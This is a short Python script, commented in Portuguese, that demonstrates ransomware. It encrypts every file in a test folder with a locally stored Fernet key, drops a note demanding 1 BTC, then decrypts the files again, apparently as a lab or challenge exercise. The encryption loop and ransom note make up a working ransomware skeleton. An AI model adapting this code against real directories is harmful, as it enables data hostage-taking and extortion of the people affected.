import os
from cryptography.fernet import Fernet

# 1. Geração e Salvamento da Chave
def generate_key():
    key = Fernet.generate_key()
    with open("thekey.key", "wb") as key_file:
        key_file.write(key)
    return key

def load_key():
    return open("thekey.key", "rb").read()

# 2. Criptografia de Arquivos
def encrypt_files(key):
    f = Fernet(key)
    # Define a pasta de teste para evitar criptografar o sistema inteiro
    target_dir = "./test_folder" 
    
    if not os.path.exists(target_dir):
        os.makedirs(target_dir)
        with open(f"{target_dir}/teste.txt", "w") as f_test:
            f_test.write("Este é um arquivo de teste para o ransomware.")

    for file in os.listdir(target_dir):
        with open(f"{target_dir}/{file}", "rb") as original_file:
            data = original_file.read()
        
        encrypted_data = f.encrypt(data)
        
        with open(f"{target_dir}/{file}", "wb") as encrypted_file:
            encrypted_file.write(encrypted_data)
    
    # Cria a nota de resgate
    with open(f"{target_dir}/LEIA_ME.txt", "w") as note:
        note.write("SEUS ARQUIVOS FORAM CRIPTOGRAFADOS!\nPara recuperá-los, envie 1 BTC para a carteira X.")

# 3. Descriptografia (Para a parte de recuperação do desafio)
def decrypt_files(key):
    f = Fernet(key)
    target_dir = "./test_folder"
    for file in os.listdir(target_dir):
        if file == "LEIA_ME.txt" or file == "thekey.key":
            continue
        with open(f"{target_dir}/{file}", "rb") as encrypted_file:
            data = encrypted_file.read()
        
        decrypted_data = f.decrypt(data)
        
        with open(f"{target_dir}/{file}", "wb") as decrypted_file:
            decrypted_file.write(decrypted_data)
    
    os.remove(f"{target_dir}/LEIA_ME.txt")

# Fluxo de Teste
key = generate_key()
print("Criptografando arquivos...")
encrypt_files(key)
print("Arquivos sequestrados. Verifique a pasta /test_folder")

input("Pressione Enter para descriptografar e recuperar os arquivos...")
decrypt_files(key)
print("Arquivos recuperados com sucesso!")
